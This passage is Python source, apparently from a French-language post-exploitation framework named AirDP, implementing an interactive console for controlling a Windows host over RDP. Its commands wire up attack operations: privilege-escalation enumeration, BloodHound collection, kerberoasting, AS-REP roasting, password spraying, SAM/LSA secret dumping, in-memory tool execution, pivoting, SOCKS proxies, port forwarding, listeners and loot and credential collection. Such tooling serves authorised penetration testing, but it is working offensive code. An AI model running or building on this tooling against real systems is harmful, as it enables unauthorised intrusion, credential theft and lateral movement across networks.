            if len(toks) > 1:
                try:
                    interval = float(toks[1])
                except Exception:
                    pass
            pid = clipmod.start_sync(self.target, interval=interval)
            print(f"[+] synchro clipboard active (pid={pid})")
        elif action == "stop":
            clipmod.stop_sync(self.target)
            print("[+] synchro clipboard arrêtée")
        elif action == "files":
            resp = client.clip_files_get(timeout=10.0)
            out = resp.get("out") or ""
            print(out if out.strip() else "(aucun fichier dans le presse-papiers Windows)")
        elif action == "putfile":
            if len(toks) < 2:
                print("usage: clip putfile <local> [winpath]")
                return
            try:
                from .cli import _push_file
                from .transfer import win_temp_dir

                local = os.path.expanduser(toks[1])
                win_path = toks[2] if len(toks) > 2 else (win_temp_dir(client) + os.path.basename(local))
                _push_file(self.target, local, win_path, creds=creds)
                r = client.clip_files_set(win_path, timeout=10.0)
                if not r.get("ok"):
                    print("[!] " + (r.get("err") or "clipboard files failed"), file=sys.stderr)
                else:
                    print(f"[+] fichier copié dans le presse-papiers Windows : {win_path}")
            except Exception as e:
                print(f"[!] {e}", file=sys.stderr)
        elif action == "getfiles":
            try:
                from .cli import _pull_file

                resp = client.clip_files_get(timeout=10.0)
                paths = [l.strip() for l in (resp.get("out") or "").splitlines() if l.strip()]
                if not paths:
                    print("(aucun fichier dans le presse-papiers Windows)")
                    return
                dest_dir = os.path.expanduser(toks[1]) if len(toks) > 1 else "."
                os.makedirs(dest_dir, exist_ok=True)
                saved = []
                for rp in paths:
                    base = rp.replace("\\", "/").rstrip("/").split("/")[-1]
                    lp = os.path.join(dest_dir, base)
                    _pull_file(self.target, rp, lp, creds=creds)
                    saved.append(os.path.abspath(lp))
                try:
                    import shutil as _shutil

                    if _shutil.which("xclip") and os.environ.get("DISPLAY"):
                        uris = "\r\n".join("file://" + p for p in saved)
                        subprocess.run(
                            ["xclip", "-selection", "clipboard", "-t", "text/uri-list", "-i"],
                            input=uris.encode(),
                            stdout=subprocess.DEVNULL,
                            stderr=subprocess.DEVNULL,
                            timeout=2,
                        )
                except Exception:
                    pass
            except Exception as e:
                print(f"[!] {e}", file=sys.stderr)
        else:
            print("usage: clip get | set <texte> | sync [sec] | stop | files | putfile <local> [winpath] | getfiles [destdir]")

    def _cmd_pivot(self, rest):
        toks = _safe_split(rest) if rest.strip() else []
        action = toks.pop(0).lower() if toks else "status"
        if action in ("up", "start"):
            opts = {"mode": "auto", "interface": "airdp", "bind_port": 11443, "kali_ip": None, "agent_timeout": 45}
            i = 0
            while i < len(toks):
                t = toks[i]
                if t in ("--mode", "--interface", "--bind-port", "--kali-ip", "--agent-timeout") and i + 1 < len(toks):
                    key = t[2:].replace("-", "_")
                    val = toks[i + 1]
                    if key in ("bind_port", "agent_timeout"):
                        try:
                            val = int(val)
                        except Exception:
                            pass
                    opts[key] = val
                    i += 2
                else:
                    i += 1
            try:
                st = pivotmod.pivot_up(
                    self.target,
                    interface=opts["interface"],
                    bind_port=opts["bind_port"],
                    kali_ip=opts["kali_ip"],
                    agent_timeout=opts["agent_timeout"],
                    mode=opts["mode"],
                )
                print(f"[+] pivot: {st.get('status')} mode={st.get('mode')} iface={st.get('interface')}")
            except Exception as e:
                print(f"[!] pivot: {e}", file=sys.stderr)
        elif action in ("down", "stop"):
            stopped = pivotmod.pivot_down(self.target)
            print("[+] pivot arrêté" if stopped else "[*] pivot non actif")
        elif action == "status":
            st = pivotmod.pivot_status(self.target)
            if not st:
                print("pivot: none")
            else:
                for k in ["status", "alive", "mode", "interface", "kali_ip", "port", "laddr", "bind_port", "agent_id", "pid", "log", "error"]:
                    if k in st:
                        print(f"{k}: {st[k]}")
        elif action == "log":
            print(tail(pivotmod.pivot_paths(self.target)["log"], 80))
        else:
            print("usage: pivot up|down|status|log")

    def _cmd_setup(self):
        ok = setup_all(
            self.target,
            self.rdp_password,
            self.rdp_login,
            self.win_login,
            self.win_pass,
        )
        return ok

    def run(self):
        use_ptk = sys.stdin.isatty() and sys.stdout.isatty()
        ps = None
        rl = None
        hist = session_dir(self.target) / "console_history"
        try:
            hist.parent.mkdir(parents=True, exist_ok=True)
        except Exception:
            pass
        if use_ptk:
            try:
                from prompt_toolkit import PromptSession
                from prompt_toolkit.history import FileHistory

                from prompt_toolkit.auto_suggest import AutoSuggestFromHistory

                ps = PromptSession(
                    history=FileHistory(str(hist)),
                    completer=AirDPCompleter(self.target),
                    complete_while_typing=True,
                    auto_suggest=AutoSuggestFromHistory(),
                )
            except Exception:
                ps = None
                use_ptk = False
        if not use_ptk:
            rl = _enable_readline(self.target, hist)
        print("\n[*] Console AirDP prête. Tapez 'help' ou directement une commande Windows.")
        while True:
            prompt = "AirDP » "
            try:
                if use_ptk:
                    line = ps.prompt(prompt)
                else:
                    line = input(prompt)
                    if rl is not None and line.strip():
                        try:
                            rl.write_history_file(str(hist))
                        except Exception:
                            pass
            except KeyboardInterrupt:
                print("\n^C")
                _cleanup_target_session(self.target)
                print(f"[+] Session arrêtée et connexion RDP fermée : {self.target}")
                break
            except EOFError:
                _cleanup_target_session(self.target)
                print(f"[+] Session arrêtée et connexion RDP fermée : {self.target}")
                break
            line = line.strip("\r\n")
            if not line.strip():
                continue
            stripped = line.strip()
            if stripped:
                import re as _re

                logged = _re.sub(r"(?i)((?:^|\s)(?:-p|--password|--pass|-hashes|--hashes)\s+)\S+", r"\1***", stripped)
                self._journal("input", text=logged)
            low = stripped.lower()
            if low in ("exit", "quit"):
                _cleanup_target_session(self.target)
                print(f"[+] Session arrêtée et connexion RDP fermée : {self.target}")
                break
            if low in ("help", "?"):
                self._print_help()
                continue
            if stripped.startswith("!"):
                local_cmd = stripped[1:].strip()
                if local_cmd:
                    safe_env = {k: v for k, v in self.local_env.items()
                                if k not in ("AIRDP_WIN_PASS", "WINPASS", "AIRDP_PASSWORD", "AIRDP_VAULT_PASSWORD")}
                    try:
                        subprocess.run(local_cmd, shell=True, env=safe_env)
                    except KeyboardInterrupt:
                        print("^C")
                continue
            head = stripped.split(None, 1)[0].lower()
            rest = stripped.split(None, 1)[1] if len(stripped.split(None, 1)) > 1 else ""
            if head in ("status", "statut"):
                try:
                    from .cli import _print_status

                    _print_status(self.target)
                except Exception as e:
                    print(f"[!] {e}", file=sys.stderr)
                continue
            if head == "exec":
                if not rest:
                    print("usage: exec <commande>")
                    continue
                self._remote(rest)
                continue
            if head == "shell":
                try:
                    from .cli import run_shell

                    run_shell(self.target)
                except Exception as e:
                    print(f"[!] {e}", file=sys.stderr)
                continue
            if head in ("push", "upload"):
                try:
                    from .cli import _push_file

                    toks = shlex.split(rest)
                    if not toks:
                        print("usage: push <local> [remote]")
                        continue
                    _push_file(self.target, toks[0], toks[1] if len(toks) > 1 else None, creds=(self.win_user, self.win_pass, self.win_domain))
                except Exception as e:
                    print(f"[!] {e}", file=sys.stderr)
                continue
            if head in ("pull", "download"):
                try:
                    from .cli import _pull_file

                    toks = shlex.split(rest)
                    if not toks:
                        print("usage: pull <remote> [local]")
                        continue
                    _pull_file(self.target, toks[0], toks[1] if len(toks) > 1 else None, creds=(self.win_user, self.win_pass, self.win_domain))
                except Exception as e:
                    print(f"[!] {e}", file=sys.stderr)
                continue
            if head == "clip":
                self._cmd_clip(rest)
                continue
            if head == "pivot":
                self._cmd_pivot(rest)
                continue
            if head == "bootstrap":
                try:
                    ok, msg = rdp.bootstrap_agent(self.target, timeout=40.0, force=True)
                    print(("[+] " if ok else "[!] ") + msg)
                    if ok:
                        pid = clipmod.start_sync(self.target)
                        print(f"[*] synchro clipboard pid={pid}")
                except Exception as e:
                    print(f"[!] bootstrap: {e}", file=sys.stderr)
                continue
            if head in ("setup", "reconnect"):
                self._cmd_setup()
                continue
            if head in ("screen", "screenshot"):
                p = rdp.capture_screen(self.target)
                print(p if p else "[!] capture d'écran impossible")
                continue
            if head == "privesc":
                try:
                    toks = shlex.split(rest) if rest.strip() else []
                except ValueError as e:
                    print(f"[!] {e}", file=sys.stderr)
                    continue
                fg, toks = self._pop_bg_flags(toks)
                mod = toks[0].lower() if toks else "peas"
                margs = toks[1:] if toks else []
                if mod in ("help", "?", "-h", "--help"):
                    print("usage: privesc [peas|winpeas|powerup|seatbelt] [args] [--fg]")
                    continue
                try:
                    self._run_privesc(mod, margs, fg=fg)
                except KeyboardInterrupt:
                    print("\n[*] privesc interrompu")
                except Exception as e:
                    print(f"[!] {e}", file=sys.stderr)
                continue
            if head in ("peas", "winpeas", "powerup"):
                try:
                    toks = shlex.split(rest) if rest.strip() else []
                    fg, toks = self._pop_bg_flags(toks)
                    self._run_privesc(head if head != "peas" else "peas", toks, fg=fg)
                except KeyboardInterrupt:
                    print("\n[*] privesc interrompu")
                except Exception as e:
                    print(f"[!] {e}", file=sys.stderr)
                continue
            if head in ("bloodhound", "sharphound"):
                try:
                    toks = shlex.split(rest) if rest.strip() else []
                    fg, toks = self._pop_bg_flags(toks)
                    from .playbook import run_bloodhound

                    creds = (self.win_user, self.win_pass, self.win_domain)
                    fn = lambda out=None: run_bloodhound(self.target, toks or None, out=out, creds=creds)
                    if fg:
                        fn(out=None)
                    else:
                        self._submit_task("bloodhound" + (" " + " ".join(toks) if toks else ""), fn)
                except KeyboardInterrupt:
                    print("\n[*] streaming interrompu")
                except Exception as e:
                    print(f"[!] {e}", file=sys.stderr)
                continue
            if head in ("kerberoast", "kerb"):
                try:
                    toks = shlex.split(rest) if rest.strip() else []
                    fg, _toks = self._pop_bg_flags(toks)
                    from .ad import run_kerberoast

                    fn = lambda out=None: run_kerberoast(self.target, out=out)
                    if fg:
                        fn(out=None)
                    else:
                        self._submit_task("kerberoast", fn)
                except KeyboardInterrupt:
                    print("\n[*] interrompu")
                except Exception as e:
                    print(f"[!] {e}", file=sys.stderr)
                continue
            if head in ("asreproast", "asrep"):
                try:
                    toks = shlex.split(rest) if rest.strip() else []
                    fg, _toks = self._pop_bg_flags(toks)
                    from .ad import run_asreproast

                    fn = lambda out=None: run_asreproast(self.target, out=out)
                    if fg:
                        fn(out=None)
                    else:
                        self._submit_task("asreproast", fn)
                except KeyboardInterrupt:
                    print("\n[*] interrompu")
                except Exception as e:
                    print(f"[!] {e}", file=sys.stderr)
                continue
            if head == "enum":
                try:
                    toks = shlex.split(rest) if rest.strip() else []
                    fg, toks = self._pop_bg_flags(toks)
                    from .ad import run_enum

                    fn = lambda out=None: run_enum(self.target, modules=toks or None, out=out)
                    if fg:
                        fn(out=None)
                    else:
                        self._submit_task("enum" + (" " + " ".join(toks) if toks else ""), fn)
                except KeyboardInterrupt:
                    print("\n[*] interrompu")
                except Exception as e:
                    print(f"[!] {e}", file=sys.stderr)
                continue
            if head == "spray":
                try:
                    from .nxc import run_spray
                    toks = shlex.split(rest)
                    if len(toks) < 3:
                        print("usage: spray <cible> <user> <password> [--delay N] [--protocol smb|ldap|winrm]")
                        continue
                    spray_targets = [toks[0]]
                    spray_users = [toks[1]]
                    spray_passwords = [toks[2]]
                    delay = 0
                    jitter = 0
                    protocol = "smb"
                    i = 3
                    while i < len(toks):
                        if toks[i] == "--delay" and i + 1 < len(toks):
                            delay = float(toks[i + 1]); i += 2
                        elif toks[i] == "--jitter" and i + 1 < len(toks):
                            jitter = float(toks[i + 1]); i += 2
                        elif toks[i] == "--protocol" and i + 1 < len(toks):
                            protocol = toks[i + 1]; i += 2
                        elif toks[i] == "-u" and i + 1 < len(toks):
                            spray_users.append(toks[i + 1]); i += 2
                        elif toks[i] == "-p" and i + 1 < len(toks):
                            spray_passwords.append(toks[i + 1]); i += 2
                        else:
                            spray_targets.append(toks[i]); i += 1
                    run_spray(spray_targets, spray_users, spray_passwords, protocol=protocol, delay=delay, jitter=jitter)
                except KeyboardInterrupt:
                    print("\n[!] spray interrompu")
                except Exception as e:
                    print(f"[!] {e}", file=sys.stderr)
                continue
            if head in ("bg", "background"):
                if not rest.strip():
                    print("usage: bg <commande>")
                    continue
                try:
                    from .playbook import start_bg_job

                    start_bg_job(self.target, rest.strip())
                except Exception as e:
                    print(f"[!] {e}", file=sys.stderr)
                continue
            if head == "jobs":
                try:
                    from . import tasks
                    from .playbook import list_bg_jobs

                    tks = tasks.list_tasks(self.target)
                    jobs = list_bg_jobs(self.target)
                    if not tks and not jobs:
                        print("aucun job")
                    if tks:
                        print("Tâches AirDP :")
                    for t in tks:
                        extra = f" rc={t.get('rc')}" if t.get("status") != "running" else ""
                        print(f"  {t.get('id')}  {t.get('status')}{extra}  {str(t.get('name'))[:80]}")
                    if jobs:
                        print("Jobs Windows :")
                    for j in jobs:
                        extra = f" rc={j.get('rc')}" if j.get("status") == "done" else ""
                        print(f"  {j.get('id')}  {j.get('status')}{extra}  {str(j.get('command'))[:100]}")
                    try:
                        from . import vault as vaultmod

                        if vaultmod.VAULT.exists() and (os.environ.get("AIRDP_VAULT_PASSWORD") or vaultmod._KEY_CACHE.get("password")):
                            pbs = [p for p in vaultmod.list_playbooks(self.target) if not p.get("done")]
                            if pbs:
                                print(f"[*] {len(pbs)} playbook(s) en attente — 'playbook' pour lister")
                    except Exception:
                        pass
                except Exception as e:
                    print(f"[!] {e}", file=sys.stderr)
                continue
            if head == "tasks":
                try:
                    from . import tasks

                    tks = tasks.list_tasks(self.target)
                    if not tks:
                        print("aucune tâche")
                    for t in tks:
                        extra = f" rc={t.get('rc')}" if t.get("status") != "running" else ""
                        print(f"{t.get('id')}  {t.get('status')}{extra}  {str(t.get('name'))[:90]}")
                        if t.get("log"):
                            print(f"    log: {t.get('log')}")
                except Exception as e:
                    print(f"[!] {e}", file=sys.stderr)
                continue
            if head in ("attach", "attach-job"):
                if not rest.strip():
                    print("usage: attach <id|numéro>")
                    continue
                try:
                    from . import tasks as tasksmod
                    from .playbook import attach_bg_job, list_bg_jobs

                    arg = rest.strip()
                    task = tasksmod.get_task(self.target, arg)
                    if task:
                        rc = tasksmod.attach_task(self.target, arg)
                        if rc not in (0, None):
                            print(f"[!] tâche terminée rc={rc}", file=sys.stderr)
                        continue
                    jobs = list_bg_jobs(self.target)
                    jid = jobs[int(arg) - 1]["id"] if arg.isdigit() and 1 <= int(arg) <= len(jobs) else arg
                    attach_bg_job(self.target, jid)
                except KeyboardInterrupt:
                    print("\n[*] attach interrompu (tâche/job toujours actif)")
                except Exception as e:
                    print(f"[!] {e}", file=sys.stderr)
                continue
            if head in ("kill", "kill-job"):
                if not rest.strip():
                    print("usage: kill <id|numéro>")
                    continue
                try:
                    from .playbook import kill_bg_job, list_bg_jobs

                    jobs = list_bg_jobs(self.target)
                    arg = rest.strip()
                    jid = jobs[int(arg) - 1]["id"] if arg.isdigit() and 1 <= int(arg) <= len(jobs) else arg
                    kill_bg_job(self.target, jid)
                    print(f"[+] job tué : {jid}")
                except Exception as e:
                    print(f"[!] {e}", file=sys.stderr)
                continue
            if head == "loot":
                try:
                    from .extras import loot_files

                    files = loot_files()
                    if not files:
                        print("loot vide")
                    for f in files:
                        print(f"{f.stat().st_size:>10}  {time.strftime('%Y-%m-%d %H:%M:%S', time.localtime(f.stat().st_mtime))}  {f}")
                except Exception as e:
                    print(f"[!] {e}", file=sys.stderr)
                continue
            if head in ("modules", "module"):
                try:
                    toks = shlex.split(rest)
                    if toks and toks[0].lower() in ("update", "install"):
                        from .extras import update_modules

                        for name, ok, info in update_modules():
                            print(f"[{'OK' if ok else 'WARN'}] {name}: {info}")
                    else:
                        from .extras import modules_info

                        for name, path, size, ok in modules_info():
                            print(f"[{'OK' if ok else 'WARN'}] {name:<20} {path}" + (f" ({size})" if ok else " (manquant)"))
                except Exception as e:
                    print(f"[!] {e}", file=sys.stderr)
                continue
            if head == "doctor":
                try:
                    from .extras import doctor

                    doctor(self.target)
                except Exception as e:
                    print(f"[!] {e}", file=sys.stderr)
                continue
            if head == "clean":
                try:
                    from .extras import clean_windows

                    clean_windows(self.target, clean_all=("--all" in rest.split()))
                    try:
                        from . import resilience

                        removed = resilience.cleanup_xfer(self.target, age_seconds=0)
                    except Exception:
                        removed = []
                    print("[+] fichiers temporaires Windows nettoyés" + (" (mode --all)" if "--all" in rest.split() else "") + f" ; xfer={len(removed)}")
                except Exception as e:
                    print(f"[!] {e}", file=sys.stderr)
                continue
            if head == "catalog":
                try:
                    from . import catalog

                    for r in catalog.list_tools():
                        tag = "OK" if r.get("available") else "WARN"
                        hint = f"  [{r.get('args_hint')}]" if r.get("args_hint") else ""
                        print(f"[{tag}] {r.get('name'):<12} {r.get('kind'):<18} {r.get('description', '')}{hint}")
                except Exception as e:
                    print(f"[!] {e}", file=sys.stderr)
                continue
            if head == "memexec":
                try:
                    from . import catalog

                    toks = _safe_split(rest)
                    fg, toks = self._pop_bg_flags(toks)
                    if not toks:
                        print("usage: memexec <outil|chemin> [arguments] [--fg]")
                        continue
                    fn = lambda out=None: catalog.run_tool(self.target, toks[0], toks[1:], out=out)
                    if fg:
                        rc = fn(out=None)
                        if rc not in (0, None):
                            print(f"[!] memexec rc={rc}", file=sys.stderr)
                    else:
                        self._submit_task("memexec " + " ".join(toks[:2]), fn)
                except KeyboardInterrupt:
                    print("\n[*] memexec interrompu")
                except Exception as e:
                    print(f"[!] {e}", file=sys.stderr)
                continue
            if head == "report":
                try:
                    from . import report as reportmod

                    toks = _safe_split(rest)
                    fmt = "md"
                    out_path = None
                    for i, t in enumerate(toks):
                        if t.lower() in ("md", "markdown", "html", "htm", "json"):
                            fmt = t.lower()
                        elif i > 0 and toks[i - 1].lower() in ("-o", "--output"):
                            out_path = t
                    if "--output" in toks:
                        idx = toks.index("--output")
                        out_path = toks[idx + 1] if len(toks) > idx + 1 else out_path
                    path, data = reportmod.generate_report(self.target, fmt=fmt, output=out_path)
                    print(f"[+] rapport généré: {path} ({len(data.get('loot') or [])} loot, {len(data.get('credentials') or [])} creds)")
                except Exception as e:
                    print(f"[!] {e}", file=sys.stderr)
                continue
            if head == "recover":
                try:
                    from . import resilience

                    info = resilience.recover_session(self.target, password=self.rdp_password or None)
                    print(f"[+] recover: reconnected={info.get('reconnected')} bootstrapped={info.get('bootstrapped')} post={info.get('post_connect')}")
                except Exception as e:
                    print(f"[!] {e}", file=sys.stderr)
                continue
            if head == "portfwd":
                try:
                    from .extras import start_portfwd, stop_portfwd, _load_portfwd

                    toks = shlex.split(rest)
                    sub = toks[0].lower() if toks else "list"
                    if sub == "add" and len(toks) >= 3:
                        e = start_portfwd(self.target, toks[1], toks[2])
                        print(f"[+] portfwd 127.0.0.1:{e['lport']} -> {e['dest']} (pid={e['pid']})")
                    elif sub in ("list", "ls"):
                        for e in _load_portfwd(self.target):
                            print(f"127.0.0.1:{e['lport']} -> {e['dest']} (pid={e['pid']})")
                    elif sub in ("del", "remove", "stop") and len(toks) >= 2:
                        ok = stop_portfwd(self.target, toks[1])
                        print("[+] portfwd arrêté" if ok else "[*] introuvable")
                    else:
                        print("usage: portfwd add <lport> <host:port> | list | del <lport>")
                except Exception as e:
                    print(f"[!] {e}", file=sys.stderr)
                continue
            if head == "route":
                try:
                    from .extras import route_add, route_del, route_list

                    toks = shlex.split(rest)
                    sub = toks[0].lower() if toks else "list"
                    if sub in ("list", "ls"):
                        print(route_list())
                    elif sub == "add" and len(toks) >= 2:
                        dev = toks[2] if len(toks) >= 3 else "airdp"
                        rc = route_add(toks[1], dev)
                        print(f"[{'+' if rc == 0 else '!'}] route add rc={rc}")
                    elif sub in ("del", "delete", "remove") and len(toks) >= 2:
                        dev = toks[2] if len(toks) >= 3 else "airdp"
                        rc = route_del(toks[1], dev)
                        print(f"[{'+' if rc == 0 else '!'}] route del rc={rc}")
                    else:
                        print("usage: route list | add <cidr> [dev] | del <cidr> [dev]")
                except Exception as e:
                    print(f"[!] {e}", file=sys.stderr)
                continue
            if head == "socks5":
                try:
                    from .extras import start_socks5, stop_socks5, socks_pid_file

                    toks = shlex.split(rest)
                    sub = toks[0].lower() if toks else "status"
                    if sub == "start":
                        port = int(toks[1]) if len(toks) > 1 else 1080
                        pid = start_socks5(self.target, port)
                        print(f"[+] SOCKS5 127.0.0.1:{port} (pid={pid})")
                    elif sub in ("stop", "kill"):
                        stop_socks5(self.target)
                        print("[+] SOCKS5 arrêté")
                    else:
                        pf = socks_pid_file(self.target)
                        print("SOCKS5 actif" if pf.exists() else "SOCKS5 inactif")
                except Exception as e:
                    print(f"[!] {e}", file=sys.stderr)
                continue
            if head == "sessions":
                try:
                    targets = _saved_targets()
                    if not targets:
                        print("aucune session")
                    for i, t in enumerate(targets, 1):
                        print(f"[{i}] {t:<38} {_session_line(t)}")
                except Exception as e:
                    print(f"[!] {e}", file=sys.stderr)
                continue
            if head == "journal":
                try:
                    from .extras import decrypt_journal_text, encrypt_journal, journal_enc_file, journal_plain_file

                    toks = shlex.split(rest) if rest.strip() else []
                    sub = toks[0].lower() if toks else "show"
                    plain = journal_plain_file(self.target)
                    enc = journal_enc_file(self.target)
                    text = None
                    if sub == "export":
                        from . import journal as journalmod

                        fmt = toks[1] if len(toks) > 1 else "md"
                        out_path = toks[2] if len(toks) > 2 else None
                        content, count = journalmod.export_journal(self.target, fmt=fmt, output=out_path)
                        if out_path:
                            print(f"[+] journal exporté: {out_path} ({count} entrées)")
                        else:
                            print(content)
                        continue
                    if sub in ("encrypt", "chiffrer"):
                        ok, nbytes, path = encrypt_journal(self.target, delete_plain=("--delete" in toks))
                        if ok:
                            print(f"[+] journal chiffré: {path} ({nbytes} octets)")
                            if "--delete" in toks:
                                print("[+] journal en clair supprimé")
                        else:
                            print("[*] aucun journal en clair")
                        continue
                    if sub in ("decrypt", "dechiffrer"):
                        text = decrypt_journal_text(self.target)
                        if text is None:
                            print("[*] aucun journal chiffré")
                        else:
                            lines = text.splitlines()
                            print(f"# {enc} déchiffré ({len(lines)} entrées)")
                            for line in lines[-50:]:
                                print(line)
                        continue
                    if sub in ("search", "grep"):
                        term = " ".join(toks[1:]).strip().lower()
                        if not term:
                            print("usage: journal search <texte>")
                            continue
                        source = plain.read_text(errors="replace") if plain.exists() else (decrypt_journal_text(self.target) or "")
                        matches = [line for line in source.splitlines() if term in line.lower()]
                        print(f"# {len(matches)} résultat(s)")
                        for line in matches[-100:]:
                            print(line)
                        continue
                    if plain.exists():
                        p = plain
                        text = p.read_text(errors="replace")
                    elif enc.exists():
                        p = enc
                        text = decrypt_journal_text(self.target) or ""
                    else:
                        print("journal vide")
                        continue
                    lines = text.splitlines()
                    n = int(rest.strip()) if rest.strip().isdigit() else 20
                    print(f"# {p} ({len(lines)} entrées)")
                    for line in lines[-n:]:
                        print(line)
                except Exception as e:
                    print(f"[!] {e}", file=sys.stderr)
                continue
            if head in ("use", "switch", "session"):
                try:
                    targets = _saved_targets()
                    arg = rest.strip()
                    if not arg:
                        for i, t in enumerate(targets, 1):
                            print(f"[{i}] {t:<38} {_session_line(t)}")
                        continue
                    newt = targets[int(arg) - 1] if arg.isdigit() and 1 <= int(arg) <= len(targets) else arg
                    parse_target(newt)
                    self.target = newt
                    self.local_env["AIRDP_TARGET"] = newt
                    try:
                        from .vault import load_profiles

                        prof = load_profiles().get(newt)
                        if prof:
                            self.rdp_login = prof.get("rdp_login") or self.rdp_login
                            self.win_login = prof.get("win_login") or self.win_login
                            self.win_domain = prof.get("win_domain", self.win_domain)
                            self.win_user = prof.get("win_user", self.win_user)
                    except Exception:
                        pass
                    try:
                        from . import vault as vaultmod

                        if vaultmod.VAULT.exists() and (os.environ.get("AIRDP_VAULT_PASSWORD") or vaultmod._KEY_CACHE.get("password")):
                            creds = vaultmod.vault_get(newt)
                            if creds:
                                if creds.get("rdp_password"):
                                    self.rdp_password = creds["rdp_password"]
                                if creds.get("win_password") is not None:
                                    self.win_pass = creds["win_password"]
                                if creds.get("win_login"):
                                    self.win_login = creds["win_login"]
                                    self.win_domain, self.win_user = _split_login(self.win_login)
                        self.local_env.update({
                            "AIRDP_WIN_USER": self.win_user,
                            "AIRDP_WIN_DOMAIN": self.win_domain,
                            "AIRDP_WIN_LOGIN": self.win_login,
                            "WINUSER": self.win_user,
                            "WINDOMAIN": self.win_domain,
                        })
                    except Exception:
                        pass
                    self.local_env.update({
                        "AIRDP_WIN_USER": self.win_user,
                        "AIRDP_WIN_DOMAIN": self.win_domain,
                        "AIRDP_WIN_LOGIN": self.win_login,
                        "WINUSER": self.win_user,
                        "WINDOMAIN": self.win_domain,
                    })
                    print(f"[*] cible active : {newt} ({_session_line(newt)})")
                    if AgentClient(newt).alive(max_age=10.0):
                        try:
                            clipmod.start_sync(newt)
                        except Exception:
                            pass
                except Exception as e:
                    print(f"[!] {e}", file=sys.stderr)
                continue
            if head in ("savecreds", "save"):
                try:
                    from . import credstore, vault as vaultmod

                    creds = {
                        "rdp_login": self.rdp_login,
                        "rdp_password": self.rdp_password,
                        "win_login": self.win_login,
                        "win_password": self.win_pass,
                    }
                    credstore.save_creds(self.target, creds)
                    vaultmod.save_profile(self.target, self.rdp_login, self.win_login, self.win_domain, self.win_user)
                    password = os.environ.get("AIRDP_VAULT_PASSWORD") or vaultmod._cached_password()
                    if password or vaultmod.VAULT.exists():
                        if password:
                            try:
                                vaultmod.vault_set(self.target, creds, password=password)
                            except Exception:
                                pass
                    print("[+] identifiants RDP mémorisés (chiffrés localement)")
                except Exception as e:
                    print(f"[!] {e}", file=sys.stderr)
                continue
            if head in ("loadcreds", "unlock"):
                try:
                    from . import credstore, vault as vaultmod

                    creds = None
                    try:
                        creds = credstore.load_creds(self.target)
                    except Exception:
                        creds = None
                    if not creds:
                        creds = vaultmod.vault_get(self.target)
                    if not creds:
                        print("aucun identifiant sauvegardé pour cette cible")
                        continue
                    if creds.get("rdp_password"):
                        self.rdp_password = creds["rdp_password"]
                    if creds.get("win_password") is not None:
                        self.win_pass = creds["win_password"]
                    if creds.get("win_login"):
                        self.win_login = creds["win_login"]
                        self.win_domain, self.win_user = _split_login(self.win_login)
                    self.local_env.update({
                        "AIRDP_WIN_USER": self.win_user,
                        "AIRDP_WIN_DOMAIN": self.win_domain,
                        "AIRDP_WIN_LOGIN": self.win_login,
                        "WINUSER": self.win_user,
                        "WINDOMAIN": self.win_domain,
                    })
                    print("[+] identifiants chargés depuis le coffre")
                except Exception as e:
                    print(f"[!] {e}", file=sys.stderr)
                continue
            if head in ("profiles", "profile"):
                try:
                    from .vault import load_profiles

                    data = load_profiles()
                    if not data:
                        print("aucun profil")
                    for i, (t, p) in enumerate(sorted(data.items()), 1):
                        print(f"[{i}] {t} (rdp={p.get('rdp_login')} win={p.get('win_login')})")
                except Exception as e:
                    print(f"[!] {e}", file=sys.stderr)
                continue
            if head == "listener":
                try:
                    toks = shlex.split(rest)
                    sub = toks[0].lower() if toks else "list"
                    if sub in ("add", "start") and len(toks) >= 3:
                        proto = toks[3].lower() if len(toks) > 3 else "tcp"
                        cmd = f"listener_add --addr {toks[1]} --to {toks[2]} --{proto}"
                    elif sub in ("list", "ls"):
                        cmd = "listener_list"
                    elif sub in ("stop", "del", "remove") and len(toks) >= 2:
                        cmd = f"listener_stop {toks[1]}"
                    else:
                        print("usage: listener add <addr> <to> [tcp|udp] | list | stop <id>")
                        continue
                    out_txt = pivotmod.send_proxy_command(self.target, cmd, timeout=10.0)
                    print(out_txt)
                except Exception as e:
                    print(f"[!] {e}", file=sys.stderr)
                continue
            if head in ("ad", "powerview") or head == "pv":
                if not rest.strip():
                    print("usage: ad <commande PowerView/AD>")
                    continue
                try:
                    from .ad import _ensure_powerview

                    _ensure_powerview(AgentClient(self.target), self.target)
                except Exception as e:
                    print(f"[!] PowerView: {e}", file=sys.stderr)
                self._remote(rest.strip(), colorize=True)
                continue
            if head in ("smb", "ldap", "winrm"):
                try:
                    toks = shlex.split(rest)
                    self._run_local_nxc([head] + toks)
                except Exception as e:
                    print(f"[!] {e}", file=sys.stderr)
                continue
            if head in ("par", "parallel", "pexec"):
                if not rest.strip():
                    print("usage: par <commande>")
                    continue
                self._remote(rest.strip(), parallel=True)
                continue
            if head in ("cmd", "native", "native-exec"):
                if not rest.strip():
                    print("usage: cmd <commande>")
                    continue
                self._remote(rest.strip(), engine="native")
                continue
            if head in ("nxc", "netexec"):
                try:
                    toks = shlex.split(rest)
                    if not toks:
                        print("usage: nxc <module> <cible> [options]")
                        continue
                    self._run_local_nxc(toks)
                except Exception as e:
                    print(f"[!] {e}", file=sys.stderr)
                continue
            if head in ("creds", "discovered"):
                self._cmd_creds(rest)
                continue
            if head in ("playbook", "playbooks"):
                self._cmd_playbook(rest)
                continue
            if head == "tickets":
                toks = rest.strip().split()
                cmd = "klist purge" if toks and toks[0].lower() in ("purge", "clear") else "klist"
                self._remote(cmd)
                continue
            if head == "secrets":
                try:
                    toks = shlex.split(rest)
                    if not toks:
                        toks = [parse_target(self.target)["host"]]
                    self._run_local_nxc(["smb"] + toks + ["--sam", "--lsa"])
                except Exception as e:
                    print(f"[!] {e}", file=sys.stderr)
                continue
            if head == "hop":
                try:
                    toks = shlex.split(rest)
                    if not toks:
                        print("usage: hop <user@host[:port]>")
                        continue
                    newt = toks[0]
                    parse_target(newt)
                    default_pw = None
                    try:
                        from . import vault as vaultmod

                        active = vaultmod.get_active_cred(self.target)
                        if active and active.get("password"):
                            default_pw = active["password"]
                    except Exception:
                        pass
                    pw = _ask_secret(f"Mot de passe RDP pour {newt}", default=default_pw)
                    if not rdp.is_up(newt):
                        sess, new = rdp.start_session(newt, pw)
                        print(f"[+] session RDP {'démarrée' if new else 'déjà active'} ({newt})")
                    ok, msg = rdp.bootstrap_agent(newt, timeout=20.0)
                    print(("[+] " if ok else "[!] ") + msg)
                    if ok:
                        oldt = self.target
                        self.target = newt
                        self.rdp_password = pw
                        self.local_env["AIRDP_TARGET"] = newt
                        try:
                            from .vault import load_profiles

                            prof = load_profiles().get(newt) or {}
                        except Exception:
                            prof = {}
                        if prof:
                            self.rdp_login = prof.get("rdp_login") or self.rdp_login
